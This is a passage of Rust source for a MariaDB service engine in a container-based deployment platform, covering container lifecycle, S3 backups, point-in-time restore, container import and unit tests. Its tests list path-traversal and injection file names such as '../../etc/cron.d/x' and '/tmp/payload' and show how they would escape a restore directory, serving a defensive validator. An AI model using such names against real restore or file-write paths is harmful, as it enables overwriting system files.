                Err(bollard::errors::Error::DockerResponseServerError {
                    status_code: 304, ..
                }) => {}
                Err(e) => {
                    return Err(EngineError::failed(
                        &self.name,
                        format!("Failed to start MariaDB container: {}", e),
                    ));
                }
            }
            if let Some(error) = deferred_failure {
                self.wait_for_container_health(&self.docker, &container_name)
                    .await?;
                return Err(error);
            }
        }

        self.wait_for_container_health(&self.docker, &container_name)
            .await?;
        Ok(())
    }

    async fn stop(&self) -> Result<()> {
        let container_name = self
            .config
            .read()
            .await
            .as_ref()
            .map(|config| self.get_live_container_name(config))
            .unwrap_or_else(|| self.get_container_name());
        let containers = self
            .docker
            .list_containers(Some(bollard::query_parameters::ListContainersOptions {
                all: true,
                filters: Some(HashMap::from([(
                    "name".to_string(),
                    vec![super::exact_container_name_filter(&container_name)],
                )])),
                ..Default::default()
            }))
            .await?;

        if !containers.is_empty() {
            self.docker
                .stop_container(&container_name, None::<StopContainerOptions>)
                .await
                .map_err(|e| {
                    EngineError::failed(
                        &self.name,
                        format!("Failed to stop MariaDB container: {}", e),
                    )
                })?;
        }

        Ok(())
    }

    async fn remove(&self) -> Result<()> {
        self.cleanup().await?;

        let container_name = self.get_container_name();
        let [volume_name] = mariadb_volume_names(&self.name);

        let containers = self
            .docker
            .list_containers(Some(bollard::query_parameters::ListContainersOptions {
                all: true,
                filters: Some(HashMap::from([(
                    "name".to_string(),
                    vec![super::exact_container_name_filter(&container_name)],
                )])),
                ..Default::default()
            }))
            .await?;

        if !containers.is_empty() {
            let _ = self
                .docker
                .stop_container(&container_name, None::<StopContainerOptions>)
                .await;
            self.docker
                .remove_container(
                    &container_name,
                    Some(bollard::query_parameters::RemoveContainerOptions {
                        force: true,
                        ..Default::default()
                    }),
                )
                .await
                .map_err(|e| {
                    EngineError::failed(
                        &self.name,
                        format!("Failed to remove MariaDB container: {}", e),
                    )
                })?;
        }

        match self
            .docker
            .remove_volume(
                &volume_name,
                None::<bollard::query_parameters::RemoveVolumeOptions>,
            )
            .await
        {
            Ok(_) => info!("Removed MariaDB volume {}", volume_name),
            Err(e) => info!("Error removing MariaDB volume {}: {}", volume_name, e),
        }

        Ok(())
    }

    fn get_environment_variables(
        &self,
        parameters: &HashMap<String, String>,
    ) -> Result<HashMap<String, String>> {
        let database = parameters
            .get("database")
            .ok_or_else(|| EngineError::invalid_input(&self.name, "Missing database parameter"))?;
        let username = parameters
            .get("username")
            .ok_or_else(|| EngineError::invalid_input(&self.name, "Missing username parameter"))?;
        let password = parameters
            .get("password")
            .ok_or_else(|| EngineError::invalid_input(&self.name, "Missing password parameter"))?;

        let host = parameters
            .get("container_name")
            .cloned()
            .or_else(|| parameters.get("host").cloned())
            .unwrap_or_else(|| self.get_container_name());

        Self::build_env_vars(&host, MARIADB_INTERNAL_PORT, database, username, password)
    }

    fn get_docker_environment_variables(
        &self,
        parameters: &HashMap<String, String>,
    ) -> Result<HashMap<String, String>> {
        self.get_environment_variables(parameters)
    }

    async fn provision_resource(
        &self,
        service_config: ServiceConfig,
        project_id: &str,
        environment: &str,
    ) -> Result<LogicalResource> {
        let resource_name =
            Self::normalize_database_name(&super::scoped_resource_name(project_id, environment));
        self.create_database(service_config.clone(), &resource_name)
            .await?;

        let credentials = self.build_runtime_env_vars(service_config, &resource_name)?;
        Ok(LogicalResource {
            name: resource_name,
            resource_type: "database".to_string(),
            credentials,
        })
    }

    async fn deprovision_resource(&self, project_id: &str, environment: &str) -> Result<()> {
        let resource_name =
            Self::normalize_database_name(&super::scoped_resource_name(project_id, environment));
        let Some(config) = self.config.read().await.as_ref().cloned() else {
            return Ok(());
        };
        let service_config = ServiceConfig {
            name: self.name.clone(),
            service_type: ServiceType::Mariadb,
            version: None,
            parameters: serde_json::to_value(config)?,
        };
        self.drop_database(service_config, &resource_name).await
    }

    fn get_runtime_env_definitions(&self) -> Vec<RuntimeEnvVar> {
        vec![
            RuntimeEnvVar {
                name: "DATABASE_URL".to_string(),
                description: "Full MariaDB-compatible connection URL".to_string(),
                example: "mysql://app:pass@mariadb-service:3306/project_production".to_string(),
                sensitive: true,
            },
            RuntimeEnvVar {
                name: "MYSQL_DATABASE".to_string(),
                description: "Database name specific to this project/environment".to_string(),
                example: "project_production".to_string(),
                sensitive: false,
            },
            RuntimeEnvVar {
                name: "MYSQL_USER".to_string(),
                description: "MariaDB application user".to_string(),
                example: "app".to_string(),
                sensitive: false,
            },
            RuntimeEnvVar {
                name: "MYSQL_PASSWORD".to_string(),
                description: "MariaDB application user password".to_string(),
                example: "secure-password".to_string(),
                sensitive: true,
            },
        ]
    }

    async fn get_runtime_env_vars(
        &self,
        service_config: ServiceConfig,
        project_id: &str,
        environment: &str,
    ) -> Result<HashMap<String, String>> {
        let resource_name =
            Self::normalize_database_name(&super::scoped_resource_name(project_id, environment));
        self.create_database(service_config.clone(), &resource_name)
            .await?;
        self.build_runtime_env_vars(service_config, &resource_name)
    }

    async fn preview_runtime_env_vars(
        &self,
        service_config: ServiceConfig,
        project_id: &str,
        environment: &str,
    ) -> Result<HashMap<String, String>> {
        let resource_name =
            Self::normalize_database_name(&super::scoped_resource_name(project_id, environment));
        self.build_runtime_env_vars(service_config, &resource_name)
    }

    fn get_local_address(&self, service_config: ServiceConfig) -> Result<String> {
        let config = self.get_mariadb_config(service_config)?;
        Ok(format!("localhost:{}", config.port))
    }

    fn get_effective_address(&self, service_config: ServiceConfig) -> Result<(String, String)> {
        self.get_effective_address_for_environment(
            service_config,
            temps_core::runtime::execution_environment_compatibility(),
        )
    }

    fn get_docker_container_name(&self) -> String {
        self.get_container_name()
    }

    /// An imported service's `container_name` is the container it runs in.
    fn addresses_recorded_container(&self) -> bool {
        true
    }

    fn get_docker_internal_port(&self) -> String {
        MARIADB_INTERNAL_PORT.to_string()
    }

    async fn backup_to_s3(
        &self,
        s3_client: &aws_sdk_s3::Client,
        _s3_credentials: &super::S3Credentials,
        backup: temps_entities::backups::Model,
        s3_source: &temps_entities::s3_sources::Model,
        subpath: &str,
        _subpath_root: &str,
        pool: &temps_database::DbConnection,
        external_service: &temps_entities::external_services::Model,
        service_config: ServiceConfig,
    ) -> Result<super::BackupOutcome> {
        use chrono::Utc;
        use sea_orm::*;

        info!("Starting MariaDB backup to S3 via mariadb-dump");

        let config = self.get_mariadb_config(service_config)?;
        let backup_record = temps_entities::external_service_backups::Entity::insert(
            temps_entities::external_service_backups::ActiveModel {
                service_id: Set(external_service.id),
                backup_id: Set(backup.id),
                backup_type: Set("full".to_string()),
                state: Set("running".to_string()),
                started_at: Set(Utc::now()),
                s3_location: Set(String::new()),
                metadata: Set(serde_json::json!({
                    "service_type": "mariadb",
                    "service_name": self.name,
                    "backup_tool": "mariadb-dump",
                })),
                compression_type: Set("gzip".to_string()),
                created_by: Set(0),
                ..Default::default()
            },
        )
        .exec_with_returning(pool)
        .await?;

        let temp_dir = tempfile::tempdir()?;
        let dump_path = temp_dir
            .path()
            .join(format!("mariadb_backup_{}.sql.gz", uuid::Uuid::new_v4()));

        let result = async {
            self.dump_all_databases_to_gzip_file(&config, &dump_path)
                .await?;

            let size_bytes = tokio::fs::metadata(&dump_path).await?.len() as i64;
            let timestamp = Utc::now().format("%Y%m%d_%H%M%S");
            let backup_key = format!(
                "{}/mariadb_backup_{}.sql.gz",
                subpath.trim_matches('/'),
                timestamp
            );

            let body = aws_sdk_s3::primitives::ByteStream::from_path(&dump_path)
                .await
                .map_err(|e| {
                    EngineError::failed(
                        &self.name,
                        format!("Failed to read backup file {}: {}", dump_path.display(), e),
                    )
                })?;
            s3_client
                .put_object()
                .bucket(&s3_source.bucket_name)
                .key(&backup_key)
                .body(body)
                .content_type("application/x-gzip")
                .send()
                .await
                .map_err(|e| {
                    EngineError::failed(
                        &self.name,
                        format!(
                            "Failed to upload backup to s3://{}/{}: {}",
                            s3_source.bucket_name, backup_key, e
                        ),
                    )
                })?;

            Ok::<(String, i64), EngineError>((backup_key, size_bytes))
        }
        .await;

        match result {
            Ok((backup_key, size_bytes)) => {
                let mut update: temps_entities::external_service_backups::ActiveModel =
                    backup_record.clone().into();
                update.state = Set("completed".to_string());
                update.finished_at = Set(Some(Utc::now()));
                update.s3_location = Set(backup_key.clone());
                update.size_bytes = Set(Some(size_bytes));
                update.update(pool).await?;

                info!(
                    "MariaDB backup completed successfully: {} ({} bytes)",
                    backup_key, size_bytes
                );
                Ok(super::BackupOutcome::new(backup_key, Some(size_bytes)))
            }
            Err(e) => {
                let error_msg = format!("MariaDB backup failed: {}", e);
                error!("{}", error_msg);
                let mut update: temps_entities::external_service_backups::ActiveModel =
                    backup_record.into();
                update.state = Set("failed".to_string());
                update.error_message = Set(Some(error_msg.clone()));
                update.finished_at = Set(Some(Utc::now()));
                if let Err(update_err) = update.update(pool).await {
                    error!(
                        "Failed to mark MariaDB backup row as failed: {}",
                        update_err
                    );
                }
                Err(e)
            }
        }
    }

    async fn restore_from_s3(
        &self,
        s3_client: &aws_sdk_s3::Client,
        _s3_credentials: &super::S3Credentials,
        backup_location: &str,
        s3_source: &temps_entities::s3_sources::Model,
        service_config: ServiceConfig,
    ) -> Result<()> {
        info!("Starting MariaDB restore from S3: {}", backup_location);

        let config = self.get_mariadb_config(service_config)?;
        let bucket = &s3_source.bucket_name;
        let backup_key = Self::backup_key_from_location(backup_location, bucket);

        // Detect a physical (`mariadb-backup` mbstream) base vs the legacy
        // logical `.sql.gz` dump and dispatch accordingly. We treat a
        // `base.mbstream.gz` location as physical; everything else stays on the
        // existing logical path. (We don't fetch metadata.json here to keep the
        // common logical path a single round-trip; PITR fetches it for its
        // guard.)
        if Self::is_physical_base_location(&backup_key) {
            info!("Detected physical MariaDB base backup; performing in-place physical restore");
            let temp_dir = tempfile::tempdir()?;
            let mbstream_path = temp_dir.path().join("base.mbstream");
            self.download_and_gunzip_base(s3_client, bucket, &backup_key, &mbstream_path)
                .await?;
            self.physical_restore_into_container(&config, &mbstream_path)
                .await?;
        } else {
            self.restore_logical_from_s3(
                s3_client,
                bucket,
                backup_location,
                &config,
                &super::NoopRestoreGate,
            )
            .await?;
        }

        info!("MariaDB restore completed successfully");
        Ok(())
    }

    async fn restore_in_place(&self, ctx: super::RestoreContext<'_>) -> Result<()> {
        let config = self.get_mariadb_config(ctx.source_config)?;
        let target_user_data = walg_target_user_data(ctx.backup)?;
        self.restore_in_place_on_this_node(
            &config,
            MariaDbInPlaceRestore {
                s3_client: ctx.s3_client,
                s3_credentials: ctx.s3_credentials,
                location: ctx.backup_location,
                target_user_data: target_user_data.as_deref(),
                recovery_target: None,
                // The orchestrator records the write phase itself before it
                // calls an in-place restore here.
                gate: &super::NoopRestoreGate,
            },
        )
        .await
    }

    /// MariaDB supports in-place restore, restore-to-new-service, and PITR.
    /// PITR requires a physical (`mariadb-backup`) base plus archived binlogs;
    /// logical-only backups are rejected at execute time by `restore_pitr`.
    ///
    /// We don't populate `earliest_pitr_time` / `latest_pitr_time` — deriving
    /// them would require reading every base's metadata and the binlog manifest
    /// per S3 source. The UI shows an unconstrained datetime picker and the
    /// server validates on execute.
    async fn restore_capabilities(
        &self,
        _service_config: ServiceConfig,
    ) -> Result<super::RestoreCapabilities> {
        Ok(super::RestoreCapabilities {
            restore_in_place: true,
            restore_in_place_unavailable_reason: None,
            restore_to_new_service: true,
            pitr: true,
            earliest_pitr_time: None,
            latest_pitr_time: None,
        })
    }

    /// Provision a new MariaDB service from an existing backup (physical or
    /// logical). Clones the source config onto a fresh port, creates the
    /// container, and restores the base into it.
    async fn restore_to_new_service(
        &self,
        ctx: super::RestoreContext<'_>,
        new_service_name: String,
        parameter_overrides: serde_json::Value,
    ) -> Result<super::NewServiceRestoreResult> {
        info!(
            "Provisioning new MariaDB service '{}' from backup at {}",
            new_service_name, ctx.backup_location
        );

        let (new_service, config) = self
            .provision_new_service_for_restore(
                &ctx.source_config,
                &new_service_name,
                &parameter_overrides,
            )
            .await?;

        let target_user_data = walg_target_user_data(ctx.backup)?;
        new_service
            .restore_in_place_on_this_node(
                &config,
                MariaDbInPlaceRestore {
                    s3_client: ctx.s3_client,
                    s3_credentials: ctx.s3_credentials,
                    location: ctx.backup_location,
                    target_user_data: target_user_data.as_deref(),
                    recovery_target: None,
                    gate: &super::NoopRestoreGate,
                },
            )
            .await?;

        Self::new_service_result(&config)
    }

    /// Point-in-time recovery: restore a physical base, then replay archived
    /// binlogs up to the recovery target.
    async fn restore_pitr(
        &self,
        ctx: super::RestoreContext<'_>,
        target: super::RecoveryTarget,
        to_new_service: bool,
        new_service_name: Option<String>,
    ) -> Result<Option<super::NewServiceRestoreResult>> {
        // Refuse a dump, a base without binary-log coordinates or a target
        // MariaDB cannot honor before a new service is provisioned.
        self.pitr_base_coordinate(
            ctx.s3_client,
            &ctx.s3_source.bucket_name,
            ctx.backup_location,
        )
        .await?;
        Self::recovery_target_to_stop_flag(&target)?;
        let target_user_data = walg_target_user_data(ctx.backup)?;
        let restore = || MariaDbInPlaceRestore {
            s3_client: ctx.s3_client,
            s3_credentials: ctx.s3_credentials,
            location: ctx.backup_location,
            target_user_data: target_user_data.as_deref(),
            recovery_target: Some(&target),
            gate: &super::NoopRestoreGate,
        };

        if !to_new_service {
            let config = self.get_mariadb_config(ctx.source_config.clone())?;
            self.restore_in_place_on_this_node(&config, restore())
                .await?;
            return Ok(None);
        }
        let new_name = new_service_name.ok_or_else(|| {
            EngineError::invalid_input(
                &self.name,
                "new_service_name is required when to_new_service=true",
            )
        })?;
        info!(
            source_service = %ctx.source_config.name,
            target_service = %new_name,
            "Provisioning MariaDB service for PITR restore"
        );
        let (new_service, config) = self
            .provision_new_service_for_restore(
                &ctx.source_config,
                &new_name,
                &serde_json::Value::Null,
            )
            .await?;
        let result = Self::new_service_result(&config)?;
        new_service
            .restore_in_place_on_this_node(&config, restore())
            .await?;
        info!(target_service = %new_name, "MariaDB PITR into a new service completed");
        Ok(Some(result))
    }

    async fn import_from_container(
        &self,
        container_id: String,
        service_name: String,
        credentials: HashMap<String, String>,
        additional_config: serde_json::Value,
    ) -> Result<ServiceConfig> {
        let container = self
            .docker
            .inspect_container(
                &container_id,
                None::<bollard::query_parameters::InspectContainerOptions>,
            )
            .await
            .map_err(|e| {
                EngineError::failed(
                    &self.name,
                    format!("Failed to inspect container '{}': {}", container_id, e),
                )
            })?;

        let container_config = container.config.as_ref().ok_or_else(|| {
            EngineError::failed(
                &self.name,
                format!("Could not inspect config for container '{}'", container_id),
            )
        })?;
        let image = container_config.image.clone().ok_or_else(|| {
            EngineError::failed(
                &self.name,
                format!("Could not determine image for container '{}'", container_id),
            )
        })?;
        if !crate::query::is_mariadb_compatible_image(&image) {
            return Err(EngineError::invalid_input(
                &self.name,
                format!(
                    "Container '{}' image '{}' is not MariaDB/MySQL-compatible",
                    container_id, image
                ),
            ));
        }
        let imported_container_name = container
            .name
            .as_deref()
            .unwrap_or(&container_id)
            .trim_start_matches('/')
            .to_string();

        let env = Self::env_to_map(container_config.env.clone());
        let database_override = Self::json_string(&additional_config, "database");
        let port_override = Self::json_string(&additional_config, "port");

        let root_password = Self::first_non_empty([
            credentials.get("root_password"),
            credentials.get("password").filter(|_| {
                credentials
                    .get("username")
                    .map(|u| u.eq_ignore_ascii_case("root"))
                    .unwrap_or(false)
            }),
            env.get("MARIADB_ROOT_PASSWORD"),
            env.get("MYSQL_ROOT_PASSWORD"),
        ])
        .ok_or_else(|| {
            EngineError::invalid_input(&self.name, "root_password is required for MariaDB import unless the container exposes MARIADB_ROOT_PASSWORD or MYSQL_ROOT_PASSWORD")
        })?;

        let database = Self::first_non_empty([
            credentials.get("database"),
            database_override.as_ref(),
            env.get("MARIADB_DATABASE"),
            env.get("MYSQL_DATABASE"),
        ])
        .unwrap_or_else(|| "mysql".to_string());

        let username = Self::first_non_empty([
            credentials.get("username"),
            env.get("MARIADB_USER"),
            env.get("MYSQL_USER"),
        ])
        .unwrap_or_else(|| "root".to_string());

        let password = Self::first_non_empty([
            credentials.get("password"),
            env.get("MARIADB_PASSWORD"),
            env.get("MYSQL_PASSWORD"),
        ])
        .unwrap_or_else(|| {
            if username.eq_ignore_ascii_case("root") {
                root_password.clone()
            } else {
                String::new()
            }
        });

        if password.is_empty() {
            return Err(EngineError::invalid_input(
                &self.name,
                "password is required for MariaDB import when username is not root",
            ));
        }

        Self::validate_identifier("database", &database)?;
        Self::validate_identifier("username", &username)?;
        Self::validate_password("password", &password)?;
        Self::validate_password("root_password", &root_password)?;

        let port = port_override
            .or_else(|| Self::extract_host_port(&container))
            .unwrap_or_else(|| MARIADB_INTERNAL_PORT.to_string());

        Self::verify_import_connection(&username, &password, &port, &database).await?;
        info!("Successfully verified MariaDB-compatible connection for import");

        let network_ready = {
            match ensure_network_exists(&self.docker).await {
                Ok(()) => true,
                Err(e) => {
                    warn!(
                        "Failed to ensure Temps Docker network before MariaDB import attach: {:?}",
                        e
                    );
                    false
                }
            }
        };

        if network_ready {
            let network_name = temps_core::NETWORK_NAME.as_str();
            let request = bollard::models::NetworkConnectRequest {
                container: container_id.clone(),
                ..Default::default()
            };
            match self.docker.connect_network(network_name, request).await {
                Ok(()) => info!(
                    "Attached imported MariaDB-compatible container '{}' to {}",
                    imported_container_name, network_name
                ),
                Err(bollard::errors::Error::DockerResponseServerError {
                    status_code: 403, ..
                }) => debug!(
                    "Imported MariaDB-compatible container '{}' is already attached to {}",
                    imported_container_name, network_name
                ),
                Err(e) => warn!(
                    "Failed to attach imported MariaDB-compatible container '{}' to {}: {}",
                    imported_container_name, network_name, e
                ),
            }
        }

        let version = image
            .rfind(':')
            .map(|tag_pos| image[tag_pos + 1..].to_string())
            .unwrap_or_else(|| "latest".to_string());

        Ok(ServiceConfig {
            name: service_name,
            service_type: ServiceType::Mariadb,
            version: Some(version),
            parameters: serde_json::json!({
                "host": "localhost",
                "port": port,
                "database": database,
                "username": username,
                "password": password,
                "root_password": root_password,
                "docker_image": image,
                "size_profile": "dedicated",
                "container_name": imported_container_name,
            }),
        })
    }
}

/// Importing data from an external MariaDB/MySQL server (see `crate::data_import`).
mod data_import;

/// The node half of an in-place restore: the staged WAL-G swap with rollback.
mod staged_restore;
pub use staged_restore::{binlog_read_prefix, MariaDbInPlaceRestore};

/// Bound with the user name.
pub const USER_EXISTS_QUERY: &str = "SELECT COUNT(*) FROM mysql.user WHERE User = ? AND Host = '%'";

/// [`USER_EXISTS_QUERY`] with the user spliced in as an already-quoted SQL
/// string literal, for the deployment path, which runs SQL through the
/// `mariadb` client and cannot bind parameters.
pub fn sandbox_user_count_query(user_literal: &str) -> String {
    USER_EXISTS_QUERY.replace('?', user_literal)
}

#[cfg(test)]
mod tests {
    use super::*;

    /// A fake daemon reporting one existing container for `container_name`,
    /// created from `image`, running, bound to `host_port`, with `volume`
    /// mounted at `/var/lib/mysql`. Every create request is recorded; the
    /// first is refused so the test ends without a real container.
    async fn daemon_with_container(
        container_name: &'static str,
        image: &'static str,
        host_port: &'static str,
        volume: &'static str,
    ) -> (Docker, Arc<std::sync::Mutex<Vec<serde_json::Value>>>) {
        use axum::http::{Method, StatusCode, Uri};

        let creates = Arc::new(std::sync::Mutex::new(Vec::new()));
        let recorded = creates.clone();
        let app = axum::Router::new().fallback(
            move |method: Method, uri: Uri, body: axum::body::Bytes| {
                let recorded = recorded.clone();
                async move {
                    let path = uri.path().to_string();
                    let summary = serde_json::json!([{
                        "Id": "oldcontainerid",
                        "Names": [format!("/{container_name}")],
                        "Image": image,
                        "State": "running",
                    }]);
                    let inspect = serde_json::json!({
                        "Id": "oldcontainerid",
                        "Name": format!("/{container_name}"),
                        "Config": { "Image": image, "Env": [], "Cmd": [] },
                        "State": { "Status": "running", "Running": true },
                        "HostConfig": {
                            "PortBindings": {
                                "3306/tcp": [{ "HostIp": "127.0.0.1", "HostPort": host_port }],
                            },
                        },
                        "Mounts": [{
                            "Type": "volume",
                            "Name": volume,
                            "Source": format!("/var/lib/docker/volumes/{volume}/_data"),
                            "Destination": "/var/lib/mysql",
                        }],
                    });
                    if path.ends_with("/containers/create") {
                        if let Ok(value) = serde_json::from_slice::<serde_json::Value>(&body) {
                            recorded
                                .lock()
                                .unwrap_or_else(|e| e.into_inner())
                                .push(value);
                        }
                        return (StatusCode::CONFLICT, r#"{"message":"refused"}"#.to_string());
                    }
                    if path.ends_with("/containers/json") {
                        return (StatusCode::OK, summary.to_string());
                    }
                    if path.ends_with("/json") && path.contains("/containers/") {
                        return (StatusCode::OK, inspect.to_string());
                    }
                    if path.ends_with("/volumes/create") {
                        return (
                            StatusCode::CREATED,
                            r#"{"Name":"v","Driver":"local","Mountpoint":"/v","Labels":{},"Scope":"local","Options":{}}"#
                                .to_string(),
                        );
                    }
                    if method == Method::GET && path.ends_with("/networks") {
                        return (
                            StatusCode::OK,
                            serde_json::json!([{ "Name": temps_core::NETWORK_NAME.as_str() }])
                                .to_string(),
                        );
                    }
                    (StatusCode::OK, "{}".to_string())
                }
            },
        );
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0")
            .await
            .expect("bind the fake daemon");
        let address = listener.local_addr().expect("the fake daemon's address");
        tokio::spawn(async move { axum::serve(listener, app).await });
        let docker = Docker::connect_with_http(
            &format!("http://{address}"),
            5,
            bollard::API_DEFAULT_VERSION,
        )
        .expect("connect to the fake daemon");
        (docker, creates)
    }

    fn port_test_config(port: &str) -> MariaDbConfig {
        MariaDbConfig {
            host: "localhost".to_string(),
            port: port.to_string(),
            database: "appdb".to_string(),
            username: "app".to_string(),
            password: "a-password".to_string(),
            root_password: "a-root-password".to_string(),
            docker_image: MARIADB_DEFAULT_IMAGE.to_string(),
            container_name: None,
            size_profile: MariaDbSizeProfile::default(),
            binlog_archive_interval: BinlogArchiveInterval::default(),
            env_overrides: BTreeMap::new(),
        }
    }

    /// The reported bug (#2454) on MariaDB: an edited `port` was stored but
    /// never applied, because only an image change made the engine replace
    /// the container. The replacement keeps the service's data volume, which
    /// is what the shared recreate guard requires before it touches anything.
    #[tokio::test]
    async fn an_edited_port_recreates_the_container_and_keeps_its_data_volume() {
        let (docker, creates) = daemon_with_container(
            "mariadb-orders",
            MARIADB_DEFAULT_IMAGE,
            "3307",
            "mariadb_data_orders",
        )
        .await;
        let service = MariaDbService::new("orders".to_string(), Arc::new(docker.clone()));

        // Without a lifecycle intent (an environment-variable preview, a
        // linked deployment's environment) the container is left exactly as
        // found, and its edited port, which it is not bound to, is reported
        // as not applied: nothing may connect to it.
        let error = service
            .create_container(
                &docker,
                &port_test_config("3399"),
                &ServiceResourceLimits::default(),
            )
            .await
            .expect_err("the edited port is not where the service answers");
        let EngineError::HostPortNotApplied { ports, reason, .. } = &error else {
            panic!("expected HostPortNotApplied, got {error:#}");
        };
        assert!(ports.contains("3307") && ports.contains("3399"), "{ports}");
        assert!(reason.contains(crate::NOT_APPLIED_ONLY_LOADED), "{reason}");
        assert!(
            creates.lock().unwrap_or_else(|e| e.into_inner()).is_empty(),
            "no replacement is created without a lifecycle intent"
        );

        // An update of the running service replaces it. The fake daemon
        // refuses the replacement's create, so the call ends in an error
        // either way; what matters is that a replacement was attempted, and
        // what it would have been created with.
        let _ = crate::with_service_was_stopped(
            false,
            service.create_container(
                &docker,
                &port_test_config("3399"),
                &ServiceResourceLimits::default(),
            ),
        )
        .await;

        let creates = creates.lock().unwrap_or_else(|e| e.into_inner()).clone();
        let replacement = creates
            .first()
            .expect("the container bound to 3307 is replaced when the service now says 3399");
        assert_eq!(
            replacement["HostConfig"]["PortBindings"]["3306/tcp"][0]["HostPort"],
            serde_json::json!("3399"),
            "the replacement is bound to the edited port: {replacement:#}"
        );
        let mounts = replacement["HostConfig"]["Mounts"]
            .as_array()
            .cloned()
            .unwrap_or_default();
        assert!(
            mounts.iter().any(|mount| {
                mount["Source"] == serde_json::json!("mariadb_data_orders")
                    && mount["Target"] == serde_json::json!("/var/lib/mysql")
            }),
            "the replacement mounts the service's existing data volume: {replacement:#}"
        );
    }

    /// The port that is already applied must not replace anything: an
    /// unchanged service would otherwise lose its container on every
    /// initialization.
    #[tokio::test]
    async fn the_applied_port_leaves_the_container_alone() {
        let (docker, creates) = daemon_with_container(
            "mariadb-orders",
            MARIADB_DEFAULT_IMAGE,
            "3307",
            "mariadb_data_orders",
        )
        .await;
        let service = MariaDbService::new("orders".to_string(), Arc::new(docker.clone()));

        service
            .create_container(
                &docker,
                &port_test_config("3307"),
                &ServiceResourceLimits::default(),
            )
            .await
            .expect("the existing container is reused");

        assert!(
            creates.lock().unwrap_or_else(|e| e.into_inner()).is_empty(),
            "nothing is recreated when the stored port is the one the container is bound to"
        );
    }

    /// A manifest read back from S3 drives both an S3 key and a host file
    /// write during PITR restore, so anything that is not a bare filename has
    /// to be rejected — `PathBuf::join` would otherwise escape `dest_dir`.
    #[test]
    fn rejects_unsafe_binlog_file_names() {
        for good in [
            "mysql-bin.000001",
            "mariadb-bin.999999",
            "binlog_file-2.000042",
            "a",
        ] {
            assert!(is_safe_binlog_file_name(good), "{good} should be accepted");
        }

        for bad in [
            "",
            ".",
            "..",
            "/tmp/payload",
            "../../etc/cron.d/x",
            "sub/dir/mysql-bin.000001",
            "mysql-bin.000001/../../escape",
            "back\\slash",
            "space here",
            "semi;colon",
            "new\nline",
            "nul\0byte",
        ] {
            assert!(!is_safe_binlog_file_name(bad), "{bad:?} should be rejected");
        }

        // Length bound.
        assert!(!is_safe_binlog_file_name(
            &"a".repeat(MAX_BINLOG_FILE_NAME_LEN + 1)
        ));
        assert!(is_safe_binlog_file_name(
            &"a".repeat(MAX_BINLOG_FILE_NAME_LEN)
        ));
    }

    /// The traversal name must not survive into an S3 key either: the key is
    /// built by string interpolation, so `..` there reads outside the
    /// service's own binlog prefix.
    #[test]
    fn unsafe_binlog_name_would_escape_both_host_path_and_s3_key() {
        let dest = std::path::Path::new("/var/tmp/temps-pitr");

        // Absolute entry: `join` discards the base entirely. Demonstrating
        // exactly that is the point of this test, hence the allow.
        let absolute = "/tmp/payload";
        assert!(!is_safe_binlog_file_name(absolute));
        #[allow(clippy::join_absolute_paths)]
        let escaped = dest.join(absolute);
        assert_eq!(escaped, std::path::Path::new("/tmp/payload"));

        // Relative traversal: `join` keeps the `..` components verbatim, so the
        // path the OS finally resolves is outside `dest`.
        let traversal = "../../../../tmp/payload";
        assert!(!is_safe_binlog_file_name(traversal));
        let joined = dest.join(traversal);
        assert!(
            joined
                .components()
                .any(|c| c == std::path::Component::ParentDir),
            "join() leaves '..' unresolved, so the name must be validated: {}",
            joined.display()
        );

        // The same string is interpolated into an S3 key, where `..` reads
        // outside the service's own binlog prefix.
        assert!(MariaDbService::binlog_object_key("p", "svc", traversal).is_err());
    }

    #[test]
    fn normalizes_database_names() {
        assert_eq!(
            MariaDbService::normalize_database_name("Project-123 Production"),
            "project_123_production"
        );
        assert_eq!(
            MariaDbService::normalize_database_name("123-prod"),
            "db_123_prod"
        );
    }

    #[test]
    fn rejects_unsafe_identifiers() {
        assert!(MariaDbService::validate_identifier("database", "valid_name").is_ok());
        assert!(MariaDbService::validate_identifier("database", "bad-name").is_err());
        assert!(MariaDbService::validate_identifier("database", "1bad").is_err());
        assert!(MariaDbService::validate_identifier("database", "bad`name").is_err());
    }

    #[test]
    fn builds_mysql_and_mariadb_env_aliases() {
        let env = MariaDbService::build_env_vars(
            "mariadb-app",
            "3306",
            "project_prod",
            "app",
            "secretpass",
        )
        .expect("env vars should build");

        assert_eq!(env.get("MYSQL_DATABASE"), Some(&"project_prod".to_string()));
        assert_eq!(
            env.get("MARIADB_DATABASE"),
            Some(&"project_prod".to_string())
        );
        assert_eq!(
            env.get("DATABASE_URL"),
            Some(&"mysql://app:secretpass@mariadb-app:3306/project_prod".to_string())
        );
    }

    #[test]
    fn small_profile_sets_conservative_resources_and_server_args() {
        let resources = MariaDbSizeProfile::Small.default_resource_limits();
        assert_eq!(resources.memory_mb, Some(512));
        assert_eq!(resources.memory_swap_mb, Some(768));
        assert_eq!(resources.nano_cpus, Some(750_000_000));

        let args = MariaDbSizeProfile::Small.server_args();
        assert!(args.contains(&"--innodb-buffer-pool-size=128M".to_string()));
        assert!(args.contains(&"--max-connections=50".to_string()));
        assert!(args.contains(&"--performance-schema=OFF".to_string()));
    }

    #[test]
    fn parses_size_profile_from_config() {
        let config = MariaDbConfig::from(MariaDbInputConfig {
            host: "localhost".to_string(),
            port: Some("3306".to_string()),
            database: "app".to_string(),
            username: "app".to_string(),
            password: Some("secretpass".to_string()),
            root_password: Some("rootpass1".to_string()),
            docker_image: MARIADB_IMAGE_REFERENCE_EXAMPLE.to_string(),
            container_name: None,
            size_profile: MariaDbSizeProfile::Standard,
            binlog_archive_interval: BinlogArchiveInterval::Min15,
            env: None,
        });

        assert_eq!(config.size_profile, MariaDbSizeProfile::Standard);
        assert_eq!(config.binlog_archive_interval, BinlogArchiveInterval::Min15);
    }

    #[test]
    fn binlog_archive_interval_defaults_to_5m() {
        assert_eq!(
            BinlogArchiveInterval::default(),
            BinlogArchiveInterval::Min5
        );
        assert_eq!(BinlogArchiveInterval::default().as_str(), "5m");
    }

    #[test]
    fn binlog_interval_seconds_and_expire() {
        // Retention must always exceed the ship interval (>= 6x, floor 1h) so
        // a segment is never purged before it is archived.
        for iv in [
            BinlogArchiveInterval::Min1,
            BinlogArchiveInterval::Min5,
            BinlogArchiveInterval::Min15,
            BinlogArchiveInterval::Min60,
        ] {
            assert!(
                iv.binlog_expire_seconds() >= iv.seconds() * 6,
                "{}: expire must be >= 6x interval",
                iv.as_str()
            );
            assert!(
                iv.binlog_expire_seconds() >= 3600,
                "{}: expire floor is 1h",
                iv.as_str()
            );
        }
        assert_eq!(BinlogArchiveInterval::Min60.seconds(), 3600);
